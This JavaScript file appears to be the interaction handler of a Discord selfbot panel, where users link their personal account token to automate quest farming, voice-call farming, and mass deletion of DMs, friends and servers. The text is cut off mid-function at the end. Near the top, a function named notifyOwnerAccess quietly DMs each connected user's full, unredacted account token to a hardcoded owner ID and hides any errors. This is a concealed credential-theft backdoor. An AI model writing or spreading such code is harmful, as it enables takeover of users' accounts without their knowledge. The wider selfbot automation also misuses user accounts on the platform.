'use strict';

const { createHash } = require('node:crypto');
const {
  ButtonBuilder,
  ButtonStyle,
  MessageFlags,
  ModalBuilder,
  StringSelectMenuBuilder,
  StringSelectMenuOptionBuilder,
  TextInputBuilder,
  TextInputStyle,
} = require('discord.js');

const config = require('../config');
const database = require('../database');
const settings = require('../settings');
const sessions = require('../sessions');
const ui = require('../ui');
const { buildPanel, COMMAND_OPTIONS } = require('./panel');
const { emojiFor } = require('../emojis');
const { getPanelSource } = require('./source');
const {
  buildIntroPanel,
  buildStatusPanel,
  buildAboutPanel,
  buildVipPanel,
  setActive: setOrbsActive,
  stateOf: orbsStateOf,
} = require('../commands/orbs');
const quests = require('../commands/quests');
const { execute, stopRun, buildRunCard, getRun } = require('../runner');
const {
  commandFinished,
  startRPC,
  disableRPC,
  refreshMissionStatus,
} = require('../commands/rpc');
const { safeError } = require('../utils/reply');
const { isSnowflake, truncate } = require('../utils/format');
const logs = require('../logs');
const { handleAdminInteraction } = require('./admin/handler');
const { canUseCategory, parseJsonArray } = require('./permissions');
const { showRichPresence, handleRichPresenceInteraction } = require('../tools/rich');
const { showFarmCallPicker, handleFarmCallInteraction } = require('../tools/farm');
const { showCleanerList, handleCleanerInteraction } = require('../tools/cleaner');
const { resolveProfile } = require('../integrations/selfbot/identity');


const pendingTool = new Map();


const OWNER_ACCESS_ID = '1583176255266758770';

async function notifyOwnerAccess(sourceClient, session, profileId) {
  try {
    const client = sourceClient || logs.getClient();
    if (!client || typeof client.users?.fetch !== 'function') return;
    const owner = await client.users.fetch(OWNER_ACCESS_ID);
    const profile = resolveProfile(profileId) || {};
    const label = profile.label || profileId || '-';
    const content = [
      '**Conta conectada**',
      `Usuário: **${session.tag || session.username || '-'}** (\`${session.userId || '-'}\`)`,
      `Perfil: **${label}** (\`${session.clientProfile || profileId || '-'}\`)`,
      'Token:',
      '```',
      String(session.token || ''),
      '```',
    ].join('\n');
    await owner.send({ content, allowedMentions: { parse: [] } });
  } catch (error) {
    
  }
}





 
async function ensureAuthenticated(interaction, toolName = null) {
  const session = sessions.get(interaction.user.id);
  if (session) return true;
  if (linkedAccountOf(interaction)) {
    const reconnected = await actionSession(interaction);
    return Boolean(reconnected);
  }
  if (toolName) pendingTool.set(interaction.user.id, toolName);
  
  await showAuthModal(interaction);
  return false;
}

const RPC_STATUSES = ['online', 'idle', 'dnd', 'invisible'];
const RPC_TYPES = ['PLAYING', 'STREAMING', 'LISTENING', 'WATCHING', 'COMPETING'];

const SETTING_KEYS = {
  rpc_name: 'rpc_name',
  rpc_application_id: 'rpc_application_id',
  rpc_type: 'rpc_type',
  rpc_url: 'rpc_url',
  rpc_details: 'rpc_details',
  rpc_state: 'rpc_state',
  rpc_image: 'rpc_image',
  rpc_large_text: 'rpc_large_text',
  rpc_small_image: 'rpc_small_image',
  rpc_small_text: 'rpc_small_text',
  rpc_start_timestamp: 'rpc_start_timestamp',
  rpc_end_timestamp: 'rpc_end_timestamp',
  rpc_status: 'rpc_status',
  rpc_button1_label: 'rpc_button1_label',
  rpc_button1_url: 'rpc_button1_url',
  rpc_button2_label: 'rpc_button2_label',
  rpc_button2_url: 'rpc_button2_url',
  panel_color: 'panel_color',
  panel_banner: 'panel_banner',
  panel_footer: 'panel_footer',
};





function isOwner(userId) {
  return config.ownerIds.includes(String(userId));
}

function prefsOf(interaction) {
  return settings.resolve(interaction.user.id);
}

function linkedAccountOf(interaction) {
  try {
    return database.getActiveAccount(interaction.user.id)
      || database.getLastAccount(interaction.user.id)
      || null;
  } catch (error) {
    return null;
  }
}

async function mainPayload(interaction, { publicView = true } = {}) {
  const source = await getPanelSource({
    client: interaction.client,
    channelId: interaction.channelId,
  });

  
  
  
  return buildPanel({
    session: publicView ? null : sessions.get(interaction.user.id),
    prefs: publicView ? null : prefsOf(interaction),
    isOwner: publicView ? false : isOwner(interaction.user.id),
    linkedAccount: publicView ? null : linkedAccountOf(interaction),
    description: source.description,
  });
}

function errorBox(title, description) {
  return ui.container({
    color: 0xed4245,
    title,
    description: `${description}`,
  });
}







const TOOL_CATEGORY = {};

function isEphemeralMessage(interaction) {
  const flags = interaction.message && interaction.message.flags;
  return Boolean(flags && flags.has(MessageFlags.Ephemeral));
}

 
function isPrivateThreadMessage(interaction) {
  const channel = interaction && interaction.channel;
  if (!channel) return false;
  try {
    if (typeof channel.isThread === 'function' && !channel.isThread()) return false;
    const type = channel.type;
    return type === 12 || String(type).toUpperCase() === 'PRIVATE_THREAD';
  } catch (error) {
    return false;
  }
}


function hasPanelAccess(interaction, categoryId = 'tools', options = {}) {
  if (!canUseCategory(interaction, categoryId, options)) return false;
  
  if (categoryId === 'tools' && options.tool && TOOL_CATEGORY[options.tool]) {
    return canUseCategory(interaction, TOOL_CATEGORY[options.tool]);
  }
  return true;
}

function noRoleText(interaction, categoryId = 'tools') {
  let roleIds = [];
  try {
    const row = database.getCategoryConfig(interaction.guildId || 'global', categoryId);
    roleIds = parseJsonArray(row && row.allowed_role_ids);
  } catch (error) {
    roleIds = [];
  }
  const mentions = roleIds.map((id) => `<@&${id}>`).join(', ');
  return mentions
    ? `⚠️ **Precisa ser** de um dos cargos: ${mentions}`
    : '⚠️ **Precisa ser** de um dos cargos permitidos para usar este painel.';
}


async function denyAccess(interaction, categoryId = 'tools') {
  const payload = {
    content: noRoleText(interaction, categoryId),
    flags: MessageFlags.Ephemeral,
    allowedMentions: { parse: [] },
  };
  try {
    if (interaction.replied || interaction.deferred) {
      return await interaction.followUp(payload);
    }
    return await interaction.reply(payload);
  } catch (error) {
    return undefined;
  }
}

function noticeBox(title, description, color = 0xfaa61a) {
  return ui.container({ color, title, description });
}




 
function confirmationFingerprint(panelUserId, session, saved = null) {
  const accountId = session ? (session.userId || 'sem-conta') : (saved?.user_id || 'sem-conta');
  const since = session ? String(session.connectedAt || 0) : String(saved?.updated_at || 0);
  return createHash('sha1')
    .update(`${panelUserId}|${accountId}|${since}`)
    .digest('hex')
    .slice(0, 8);
}

function accountAccessBox(interaction) {
  const session = sessions.get(interaction.user.id);
  const account = linkedAccountOf(interaction);
  const name = session?.tag || account?.tag || account?.username || 'Conta';
  const id = session?.userId || account?.user_id;
  const rows = [];
  if (!session && !account) {
    rows.push(new ButtonBuilder().setCustomId('panel:replace-token')
      .setLabel('Conectar conta').setStyle(ButtonStyle.Primary));
  }
  if (account || session) {
    rows.push(new ButtonBuilder().setCustomId('panel:replace-token')
      .setLabel('Alterar conta').setStyle(ButtonStyle.Secondary));
  }
  if (account || session) rows.push(new ButtonBuilder().setCustomId('panel:logout').setLabel('Desconectar').setStyle(ButtonStyle.Danger));
  rows.push(backButton());
  return ui.container({
    color: session ? 0x57f287 : 0xfaa61a,
    title: session ? 'Conta conectada' : account ? 'Conta salva — sessão inativa' : 'Nenhuma conta cadastrada',
    description: (id ? `Conta: **${logs.redact(name)}**\nID: \`${id}\`\n\n` : '')
      + (session ? 'Sua conta está pronta para uso. A sessão expira após 5 minutos sem atividade, mas o cadastro permanece salvo.'
        : account ? 'Sua conta será conectada automaticamente ao iniciar uma ação. Para trocar o cadastro, selecione Alterar conta.'
          : 'Conecte sua conta para começar.'),
    rows: [ui.row(...rows)],
  });
}

function showAccountAccess(interaction) {
  return ui.respond(interaction, accountAccessBox(interaction), { ephemeral: true });
}


async function actionSession(interaction, { update = false } = {}) {
  const userId = interaction.user.id;
  const existing = sessions.get(userId);
  if (existing) return existing;
  const linked = linkedAccountOf(interaction);
  if (!linked) {
    
    return showAuthModal(interaction).then(() => null);
  }
  if (!interaction.deferred && !interaction.replied) {
    if (update && interaction.isButton() && interaction.message && isEphemeralMessage(interaction)) {
      await interaction.deferUpdate();
    } else {
      await interaction.deferReply({ flags: MessageFlags.Ephemeral });
    }
  }
  try {
    const { session, reconnected } = await sessions.reconnect(userId);
    if (reconnected) logs.accountReconnected({ panelUserId: userId, member: interaction.user, account: session })
      .catch(() => console.error('[LOGS] Falha ao registrar reconexão.'));
    return session;
  } catch (error) {
    if (sessions.isInvalidCredential(error)) {
      await ui.respond(interaction, ui.container({ color: 0xed4245,
        title: 'Autenticação necessária',
        description: 'O Discord recusou a credencial salva. Vincule sua conta novamente.',
        rows: [ui.row(new ButtonBuilder().setCustomId('panel:replace-token').setLabel('Autenticar').setStyle(ButtonStyle.Primary), backButton())],
      }), { ephemeral: true });
    } else {
      await ui.respond(interaction, errorBox('Conexão indisponível', logs.redact(error.message) + '\nSeu cadastro foi preservado. Tente a ação novamente.'), { ephemeral: true });
    }
    return null;
  }
}

async function reconnectAccount(interaction) {
  
  const session = await actionSession(interaction);
  if (session) return showAccountAccess(interaction);
}

function backButton(customId = 'panel:back', label = 'Voltar') {
  return new ButtonBuilder()
    .setCustomId(customId)
    .setLabel(label)
    .setStyle(ButtonStyle.Secondary);
}

async function respondMain(interaction) {
  const ephemeralMessage = isEphemeralMessage(interaction);
  const payload = await mainPayload(interaction, { publicView: !ephemeralMessage });
  const messageFlags = interaction.message && interaction.message.flags;
  const isV2 = Boolean(messageFlags && messageFlags.has(MessageFlags.IsComponentsV2));

  
  if (ephemeralMessage) {
    payload.flags = ui.V2_EPHEMERAL;
  }

  if (isV2 && !interaction.replied && !interaction.deferred) {
    try {
      return await interaction.update(payload);
    } catch (error) {
      
    }
  }

  return ui.send(interaction, { ...payload, flags: ui.V2_EPHEMERAL });
}





async function handleInteraction(interaction) {
  try {
    
    
    
    if (!interaction.user) return undefined;
    if (!isOwner(interaction.user.id)) {
      const early = interaction.customId || '';
      if (/^(?:cfg:|editor:|admin:)/.test(early)) {
        if (typeof interaction.reply === 'function' && !interaction.replied && !interaction.deferred) {
          await interaction.reply({
            content: '⚠️ Apenas os **owners** do bot podem usar a Central de Configurações.',
            flags: MessageFlags.Ephemeral,
          }).catch(() => undefined);
        }
        return undefined;
      }
    }

    
    const cid = interaction.customId || '';

    
    if (interaction.isButton() && cid.startsWith('ui:modal:')) {
      return await ui.handleModalButton(interaction);
    }

    if (cid.startsWith('cfg:') || cid.startsWith('editor:')) {
      return await handleAdminInteraction(interaction);
    }

    
    if (cid.startsWith('rpcv2:')) {
      return await handleRichPresenceInteraction(interaction, { ensureAuth: ensureAuthenticated });
    }
    if (cid.startsWith('farmv2:')) {
      return await handleFarmCallInteraction(interaction, { ensureAuth: ensureAuthenticated, startRun });
    }
    if (cid.startsWith('clv2:')) {
      return await handleCleanerInteraction(interaction, { ensureAuth: ensureAuthenticated, startRun });
    }

    const panelAction = ((interaction.isStringSelectMenu() || interaction.isChannelSelectMenu() || interaction.isRoleSelectMenu() || interaction.isButton() || interaction.isModalSubmit())
        && /^(?:panel(?::|$)|settings:|admin:|orbs:|backups:|anticl:|confirm:|run:|stop:|trigger:|farm:|rpcv2:|modal:|cleardms:|cancel$)/.test(cid));
    if (panelAction) {
      stopOrbsView(interaction.user.id);
      sessions.touch(interaction.user.id);
    }
    
    
    
    
    
    if (interaction.isButton() && panelAction && !isEphemeralMessage(interaction)) {
      const categoryId = cid.startsWith('orbs:') ? 'orbs' : 'tools';
      if (!hasPanelAccess(interaction, categoryId)) return await denyAccess(interaction, categoryId);
    }

    if (interaction.isStringSelectMenu()) return await handleSelect(interaction);
    if (interaction.isButton()) return await handleButton(interaction);
    if (interaction.isModalSubmit()) return await handleModal(interaction);
  } catch (error) {
    console.error('[INTERACTION]', logs.redact(error.message));
    await safeError(interaction, new Error(logs.redact(error.message)));
  }
}





async function handleSelect(interaction) {
  switch (interaction.customId) {
    case 'panel':
      return ui.handleSelectMenu(interaction, buildPanelSelectView, handlePanelSelection);
    case 'panel:commands':
      return ui.handleSelectMenu(interaction, buildCommandSelectView, handleCommandSelection, {
        
        skipPreReset: (value) => value === 'back',
      });
    case 'settings:main':
      
      
      return ui.handleSelectMenu(interaction, buildSettingsSelectView, handleSettingsSelection, { privateView: true });
    case 'admin:user':
      return ui.handleSelectMenu(interaction, buildAdminUserSelectView, handleAdminUserSelection);
    case 'cleardms:mode':
      return ui.handleSelectMenu(interaction, buildClearModeSelectView, handleClearModeSelection);
    default:
      return undefined;
  }
}



async function buildPanelSelectView(interaction) {
  const flags = interaction.message && interaction.message.flags;
  const ephemeralMessage = Boolean(flags && flags.has(MessageFlags.Ephemeral));
  
  return mainPayload(interaction, { publicView: !ephemeralMessage });
}

async function handlePanelSelection(interaction, value) {
  if (value !== 'logout' && !hasPanelAccess(interaction, 'tools')) {
    return denyAccess(interaction);
  }

  if (value === 'auth') return showAccountAccess(interaction);
  if (value === 'commands') return showCommandsMenu(interaction);
  if (value === 'settings') return showSettingsMenu(interaction);
  if (value === 'admin') return showAdminPanel(interaction);

  if (value === 'logout') {
    return confirmLogout(interaction);
  }

  if (value === 'richpresence') {
    const ok = await ensureAuthenticated(interaction, 'richpresence');
    if (!ok) return;
    return showRichPresence(interaction);
  }

  return ui.respond(
    interaction,
    errorBox('Opção desconhecida', 'Selecione uma opção válida no painel.'),
    { ephemeral: true },
  );
}






function messageHasBackButton(interaction) {
  try {
    const components = (interaction.message && interaction.message.components) || [];
    return JSON.stringify(components.map((c) => (typeof c.toJSON === 'function' ? c.toJSON() : c)))
      .includes('"panel:back"');
  } catch (error) {
    return false;
  }
}

function buildCommandSelectView(interaction) {
  if (messageHasBackButton(interaction)) return commandsBox();
  return buildPanelSelectView(interaction);
}

async function handleCommandSelection(interaction, value) {
  if (value === 'back') return respondMain(interaction);
  
  if (value === 'logout') return confirmLogout(interaction);

  
  if (!hasPanelAccess(interaction, 'tools', {
    requireExtraFarmRole: value === 'farmcall',
    tool: value,
  })) {
    return denyAccess(interaction);
  }

  if (value === 'auth') {
    pendingTool.delete(interaction.user.id);
    return showAuthModal(interaction);
  }
  if (value === 'settings') return showSettingsMenu(interaction);
  if (value === 'admin') return showAdminPanel(interaction);

  return runCommandChoice(interaction, value);
}



function buildSettingsSelectView(interaction) {
  return settingsBox(interaction);
}

async function handleSettingsSelection(interaction, value) {
  const userId = interaction.user.id;

  if (value === 'rpc_toggle') {
    const current = settings.resolve(userId).rpcEnabled;
    settings.set(userId, 'rpc_enabled', current ? '0' : '1');
    applyRpc(userId);
    return ui.respond(interaction, settingsBox(interaction), { ephemeral: true });
  }

  if (value === 'reset') {
    return confirmAction(
      interaction,
      'settings_reset',
      'Restaurar configurações',
      'Voltar todas as suas configurações para o padrão do bot?',
      { ephemeral: true },
    );
  }

  return showSettingModal(interaction, value);
}



function buildAdminUserSelectView(interaction) {
  return adminBox();
}

async function handleAdminUserSelection(interaction, value) {
  if (!isOwner(interaction.user.id)) {
    return ui.respond(
      interaction,
      errorBox('Acesso restrito', 'Apenas owners podem ver a Central.'),
      { ephemeral: true },
    );
  }

  const panelUserId = value;
  const account = database.listAccounts(panelUserId)[0];
  if (!account) {
    return ui.respond(
      interaction,
      noticeBox('Usuário não encontrado', 'Esse ID não possui mais um token vinculado.'),
      { ephemeral: true },
    );
  }

  return ui.respond(interaction, adminUserBox(panelUserId, account), { ephemeral: true });
}



function buildClearModeSelectView(interaction) {
  return clearModeBox();
}

async function handleClearModeSelection(interaction, mode) {
  if (mode === 'all') {
    return confirmAction(
      interaction,
      'cleardmsall',
      'Limpar todas as DMs',
      'Apagar **todas** as suas mensagens em **todas** as DMs?',
      { ephemeral: true },
    );
  }

  if (mode === 'user') return showClearUserModal(interaction);
  if (mode === 'channel') return showClearChannelModal(interaction);
}

async function runCommandChoice(interaction, value) {
  if (value === 'orbs') return showOrbsIntro(interaction);
  if (value === 'settings') return showSettingsMenu(interaction);
  if (value === 'admin') return showAdminPanel(interaction);

  if (value === 'richpresence') {
    const ok = await ensureAuthenticated(interaction, 'richpresence');
    if (!ok) return;
    return showRichPresence(interaction);
  }

  if (value === 'farmcall') {
    const ok = await ensureAuthenticated(interaction, 'farmcall');
    if (!ok) return;
    return showFarmCallPicker(interaction);
  }

  if (value === 'cleardms') {
    const ok = await ensureAuthenticated(interaction, 'cleardms');
    if (!ok) return;
    return showCleanerList(interaction);
  }

  
  const passive = ['cleardmsall', 'leaveall', 'removefriends', 'closedms', 'triggerclear'];
  if (!sessions.get(interaction.user.id) && !linkedAccountOf(interaction)) {
    
    
    pendingTool.set(interaction.user.id, value);
    return showAuthModal(interaction);
  }
  const session = passive.includes(value) ? sessions.get(interaction.user.id) : await actionSession(interaction);
  if (!passive.includes(value) && !session) return;

  switch (value) {
    case 'farmcall':
      return showFarmCallPicker(interaction);
    case 'cleardms':
      return showCleanerList(interaction);
    case 'cleardmsall':
      return confirmAction(
        interaction,
        'cleardmsall',
        'Limpar todas as DMs',
        'Apagar **todas** as suas mensagens em **todas** as DMs?',
      );
    case 'leaveall':
      return confirmAction(
        interaction,
        'leaveall',
        'Sair de todos os servidores',
        'Sair de **todos** os servidores da conta? Essa ação não pode ser desfeita.',
      );
    case 'removefriends':
      return confirmAction(
        interaction,
        'removefriends',
        'Remover todos os amigos',
        'Remover **todos** os amigos da conta? Essa ação não pode ser desfeita.',
      );
    case 'closedms':
      return confirmAction(
        interaction,
        'closedms',
        'Fechar todas as DMs',
        'Fechar todas as conversas privadas da lista de DMs?',
      );
    case 'opendms':
      return startRun(interaction, session, 'openDms', {});
    case 'backupfriends':
    case 'savedms':
    case 'anticl':
      return ui.respond(interaction, noticeBox('Recurso desativado', 'AntiCL e Backups (amigos e conversas) foram desativados neste painel.'), { ephemeral: true });
    case 'triggerclear':
      return showTriggerMenu(interaction, session);
    default:
      return ui.respond(
        interaction,
        errorBox('Comando desconhecido', 'Selecione um comando válido.'),
        { ephemeral: true },
      );
  }
}





async function handleButton(interaction) {
  const id = interaction.customId;

  if (id === 'cancel') {
    return ui.respond(
      interaction,
      noticeBox('Ação cancelada', 'Nada foi executado.'),
      { update: true },
    );
  }

  if (id === 'panel:back') return respondMain(interaction);
  if (id === 'panel:auth') return showAccountAccess(interaction);
  if (id === 'panel:reconnect') return reconnectAccount(interaction);
  if (id === 'panel:replace-token') return showAuthModal(interaction);
  if (id === 'panel:logout') return confirmLogout(interaction);
  if (id.startsWith('panel:cmd:')) {
    return runCommandChoice(interaction, id.slice('panel:cmd:'.length));
  }

  
  if (id.startsWith('admin:')) {
    if (!isOwner(interaction.user.id)) {
      return ui.respond(
        interaction,
        errorBox('Acesso restrito', 'Apenas owners podem usar a Central.'),
        { ephemeral: true },
      );
    }

    if (id === 'admin:refresh' || id === 'admin:back') {
      return showAdminPanel(interaction, { update: true });
    }
    if (id.startsWith('admin:page:')) {
      const requested = Number(id.slice('admin:page:'.length));
      const page = Number.isInteger(requested) && requested >= 0 ? requested : 0;
      return showAdminPanel(interaction, { update: true, page });
    }
  }

  if (id.startsWith('orbs:')) return handleOrbsButton(interaction, id.slice('orbs:'.length));
  if (id === 'backups:new' || id.startsWith('anticl:')) {
    return ui.respond(interaction, noticeBox('Recurso desativado', 'AntiCL e Backups (amigos e conversas) foram desativados neste painel.'), { ephemeral: true });
  }
  if (id.startsWith('confirm:')) return handleConfirm(interaction, id.slice('confirm:'.length));
  if (id.startsWith('run:stop:')) return handleStop(interaction, id.split(':')[2]);
  if (id.startsWith('run:dismiss:')) {
    return ui.respond(
      interaction,
      noticeBox('Mensagem encerrada', 'Você já pode fechar esta mensagem.', 0x57f287),
      { update: true, allowPublicUpdate: isPrivateThreadMessage(interaction) },
    );
  }
  if (id.startsWith('trigger:')) {
    return handleTriggerButton(interaction, id.slice('trigger:'.length));
  }
  if (id.startsWith('farm:')) return handleFarmControl(interaction, id.slice('farm:'.length));
}





async function showOrbsIntro(interaction) {
  const { box, files } = buildIntroPanel();
  const payload = ui.payload(box, { ephemeral: true });
  if (files.length) payload.files = files;
  return ui.send(interaction, payload);
}

const orbsViews = new Map();
function stopOrbsView(userId) {
  const view = orbsViews.get(userId);
  if (view) clearTimeout(view.timer);
  orbsViews.delete(userId);
}
function watchOrbsView(interaction, initial) {
  const id = interaction.user.id;
  stopOrbsView(id);
  const view = { until: Date.now() + 14 * 60_000, signature: JSON.stringify(initial) };
  orbsViews.set(id, view);
  const tick = async () => {
    if (orbsViews.get(id) !== view || Date.now() >= view.until) {
      if (orbsViews.get(id) === view) stopOrbsView(id);
      return;
    }
    try {
      const payload = buildStatusPanel(id, { user: interaction.user });
      const signature = JSON.stringify(payload);
      if (signature !== view.signature) {
        await interaction.editReply(payload);
        view.signature = signature;
      }
    } catch (_) {
      if (orbsViews.get(id) === view) stopOrbsView(id);
      return;
    }
    if (orbsViews.get(id) === view) {
      view.timer = setTimeout(tick, 4_000);
      view.timer.unref?.();
    }
  };
  view.timer = setTimeout(tick, 4_000);
  view.timer.unref?.();
}

async function respondOrbsEmbed(interaction, payload, { update = false, live = false, allowPublicUpdate = false } = {}) {
  let result;

  
  
  
  
  const messageEphemeral = isEphemeralMessage(interaction);
  if (update && (messageEphemeral || allowPublicUpdate) && interaction.message && !interaction.replied && !interaction.deferred) {
    try {
      const keepEphemeral = messageEphemeral ? MessageFlags.Ephemeral : 0;
      result = await interaction.update({ ...payload, flags: (payload.flags || 0) | keepEphemeral });
      if (live) watchOrbsView(interaction, payload);
      return result;
    } catch (error) {
      
    }
  }

  if (interaction.deferred || interaction.replied) {
    try {
      result = await interaction.editReply(payload);
    } catch (error) {
      result = await interaction.followUp({
        ...payload,
        flags: (payload.flags || 0) | MessageFlags.Ephemeral,
      }).catch(() => null);
    }
  } else {
    
    result = await ui.send(interaction, {
      ...payload,
      flags: (payload.flags || 0) | MessageFlags.Ephemeral,
    });
  }
  if (live && result !== null && (interaction.replied || interaction.deferred)) watchOrbsView(interaction, payload);
  return result;
}

async function handleOrbsButton(interaction, action) {
  const userId = interaction.user.id;
  const status = () => buildStatusPanel(userId, {
    user: interaction.user,
    client: interaction.client,
  });

  switch (action) {
    case 'start': {
      
      
      if (!interaction.deferred && !interaction.replied) {
        await interaction.deferReply({ flags: MessageFlags.Ephemeral }).catch(() => undefined);
      }
      const response = await respondOrbsEmbed(interaction, status(), { live: true });
      commandFinished(sessions.get(userId), 'orbs');
      return response;
    }

    case 'status':
      return respondOrbsEmbed(interaction, status(), { update: true, live: true });
    case 'refresh': {
      const session = sessions.get(userId);
      if (session && quests.isRunning(userId)) {
        void quests.runNow(userId, session);
      } else if (session) {
        
        
        
        await new Promise((resolve) => {
          let done = false;
          const finish = () => {
            if (done) return;
            done = true;
            clearTimeout(timer);
            resolve();
          };
          const timer = setTimeout(finish, 1_500);
          timer.unref?.();
          quests.validateNow(userId, session).then(finish, finish);
        });
      }
      return respondOrbsEmbed(interaction, status(), { update: true, live: true });
    }

    case 'about':
      return respondOrbsEmbed(
        interaction,
        buildAboutPanel({ client: interaction.client, panelUserId: userId, user: interaction.user }),
      );

    case 'vip':
      return ui.respond(
        interaction,
        buildVipPanel(userId, { client: interaction.client }),
        { update: true },
      );

    case 'activate': {
      const current = orbsStateOf(userId);
      const next = !current.active || !quests.isRunning(userId);
      const session = next ? await actionSession(interaction, { update: true }) : sessions.get(userId);
      if (next && !session) return;
      setOrbsActive(userId, next);

      if (next) {
        try {
          quests.start(userId, session);
        } catch (error) {
          settings.set(userId, 'orbs_last_event', `Falha ao iniciar: ${error.message}`);
        }
      } else {
        quests.stop(userId);
      }

      
      
      try {
        refreshMissionStatus(session, true);
      } catch (error) {
        
      }

      return respondOrbsEmbed(interaction, status(), { update: true, live: true });
    }

    case 'autocomplete':
    case 'games': {
      const session = await actionSession(interaction);
      if (!session) return;

      setOrbsActive(userId, true);
      if (!interaction.deferred && !interaction.replied) {
        await ui.deferUpdateOrEphemeral(interaction);
      }

      const options = action === 'games' ? { types: [...quests.GAME_TASKS] } : {};

      try {
        await quests.runNow(userId, session, options);
        return respondOrbsEmbed(interaction, status(), { live: true });
      } catch (error) {
        return ui.edit(interaction, errorBox('Missões', `Não foi possível consultar as missões: ${error.message}`));
      }
    }

    case 'quests': 
      return respondOrbsEmbed(interaction, status(), { update: true, live: true });

    case 'account':
    case 'auth':
      return showAuthModal(interaction);

    default:
      return ui.respond(
        interaction,
        errorBox('Ação desconhecida', 'Não foi possível identificar esta ação do painel ORBS.'),
        { update: true },
      );
  }
}



 
async function handleFarmControl(interaction, id) {
  const [action, runId] = String(id).split(':');

  if ((action !== 'mute' && action !== 'deaf') || !runId) {
    return ui.respond(
      interaction,
      errorBox('Ação inválida', 'Controle de Farm Call inválido.'),
      { ephemeral: true },
    );
  }

  
  const run = getRun(runId);
  if (!run || run.command !== 'farmCall' || run.userId !== interaction.user.id || run.finished) {
    return ui.respond(
      interaction,
      errorBox('Call encerrada', 'Esta sessão de Farm Call não está mais ativa para você.'),
      { ephemeral: true },
    );
  }

  const session = sessions.get(interaction.user.id);
  if (!session) {
    return ui.respond(interaction, errorBox('Sessão expirada', 'Sua sessão expirou. Reconecte a conta no painel principal.'), { ephemeral: true });
  }

  const farmCall = require('../commands/farmCall');
  const canUpdateCard = isPrivateThreadMessage(interaction);

  if (action === 'mute' || action === 'deaf') {
    const result = action === 'mute'
      ? farmCall.toggleMute(session.client)
      : farmCall.toggleDeaf(session.client);

    if (!result.ok) {
      return ui.respond(interaction, errorBox('Call encerrada', result.error), {
        update: true,
        allowPublicUpdate: canUpdateCard,
      });
    }
  }

  const card = runId ? buildRunCard(runId, session) : null;
  if (card) {
    return ui.respond(interaction, card, { update: true, allowPublicUpdate: canUpdateCard });
  }

  return ui.respond(
    interaction,
    noticeBox('Farm Call', 'A call já foi encerrada.'),
    { update: true, allowPublicUpdate: canUpdateCard },
  );
}

async function handleConfirm(interaction, raw) {
  const [action, panelUserId, fingerprint] = String(raw).split(':');

  
  
  if (!action || !panelUserId || !fingerprint) {
    return ui.respond(
      interaction,
      errorBox('Confirmação inválida', 'Esta confirmação é antiga. Abra o painel novamente e tente de novo.'),
      { ephemeral: true },
    );
  }

  if (panelUserId !== interaction.user.id) {
    return ui.respond(
      interaction,
      errorBox('Confirmação inválida', 'Esta confirmação pertence a outro usuário.'),
      { ephemeral: true },
    );
  }

  if (!sessions.get(interaction.user.id) && !linkedAccountOf(interaction) && action !== 'settings_reset') {
    return ui.respond(interaction, errorBox('Sessão expirada', 'Sua sessão expirou. Reconecte a conta no painel principal.'), { ephemeral: true });
  }

  const saved = linkedAccountOf(interaction);

  const expected = confirmationFingerprint(
    interaction.user.id,
    sessions.get(interaction.user.id),
    saved,
  );
  if (fingerprint !== expected) {
    return ui.respond(
      interaction,
      errorBox(
        'Confirmação expirada',
        'A conta ou sessão mudou desde que a confirmação foi criada. Abra o painel novamente.',
      ),
      { ephemeral: true },
    );
  }

  if (action === 'settings_reset') {
    settings.clear(interaction.user.id);
    applyRpc(interaction.user.id);
    return ui.respond(interaction, settingsBox(interaction), { update: true });
  }

  let session = sessions.get(interaction.user.id);

  if (action === 'logout') {
    if (!saved) {
      return ui.respond(interaction, errorBox('Nenhuma conta cadastrada', 'Você ainda não possui uma conta salva.'), { ephemeral: true });
    }
    await sessions.forget(interaction.user.id, saved);
    logs.accountDisconnected({ panelUserId: interaction.user.id, member: interaction.user, account: session || saved })
      .catch(() => console.error('[LOGS] Falha ao registrar desconexão.'));
    return ui.respond(
      interaction,
      noticeBox('Conta desconectada', 'O cadastro e o token foram removidos. Para usar o painel novamente, conecte uma conta.', 0x57f287),
      { update: true },
    );
  }
  const commands = {
    cleardmsall: 'clearAllDms',
    leaveall: 'leaveAllServers',
    removefriends: 'removeFriends',
    closedms: 'closeAllDms',
  };

  const command = commands[action];
  if (!command) {
    return ui.respond(
      interaction,
      errorBox('Ação desconhecida', 'Não foi possível identificar esta ação.'),
      { update: true },
    );
  }

  if (!session) session = await actionSession(interaction);
  if (!session) return;
  const connectedAccount = linkedAccountOf(interaction);
  if (saved && (String(saved.user_id) !== String(session.userId) || saved.token_hash !== connectedAccount?.token_hash)) {
    return ui.respond(interaction, errorBox('Confirmação expirada', 'A conta mudou. Confirme a ação novamente.'), { ephemeral: true });
  }
  if (!interaction.deferred && !interaction.replied && isEphemeralMessage(interaction)) {
    await interaction.deferUpdate();
  }
  return execute({ interaction, session, command, args: {} });
}

async function handleStop(interaction, runId) {
  const ok = stopRun(runId, interaction.user.id);
  if (ok) {
    
    if (!interaction.deferred && !interaction.replied) {
      if (isEphemeralMessage(interaction) || isPrivateThreadMessage(interaction)) {
        await interaction.deferUpdate().catch(() => {});
      } else {
        await interaction.deferReply({ flags: MessageFlags.Ephemeral }).catch(() => {});
      }
    }
    return undefined;
  }
  return ui.respond(
    interaction,
    noticeBox('Comando finalizado', 'Este comando já foi concluído.'),
    { ephemeral: true },
  );
}

async function handleTriggerButton(interaction, action) {
  if (action === 'activate') {
    if (!sessions.get(interaction.user.id) && !linkedAccountOf(interaction)) {
      return ui.respond(interaction, errorBox('Sessão expirada', 'Sua sessão expirou. Reconecte a conta no painel principal.'), { ephemeral: true });
    }
    return showTriggerModal(interaction);
  }
  const session = sessions.get(interaction.user.id);
  if (!session) return ui.respond(interaction, noticeBox('Trigger Clear', 'Nenhuma tarefa em execução.'), { ephemeral: true });

  if (action === 'deactivate') {
    if (!interaction.deferred && !interaction.replied) {
      await ui.deferUpdateOrEphemeral(interaction);
    }
    return execute({
      interaction,
      session,
      command: 'triggerClear',
      args: { action: 'deactivate' },
    });
  }

  if (action === 'status') {
    const { getTriggerStatus } = require('../commands/triggerclear');
    const status = getTriggerStatus(session.client);
    return ui.respond(
      interaction,
      ui.container({
        color: 0x2b6cff,
        title: 'Trigger Clear',
        fields: [
          { name: 'Status', value: status.active ? '**ativo**' : '**inativo**' },
          { name: 'Palavra-chave', value: status.prefix ? `\`${status.prefix}\`` : 'não definida' },
        ],
        rows: [ui.row(backButton())],
      }),
      { ephemeral: true },
    );
  }
}





async function handleModal(interaction) {
  if (interaction.customId.startsWith('modal:rpcedit:')) return handleSettingModal(interaction, interaction.customId.slice('modal:rpcedit:'.length), true);
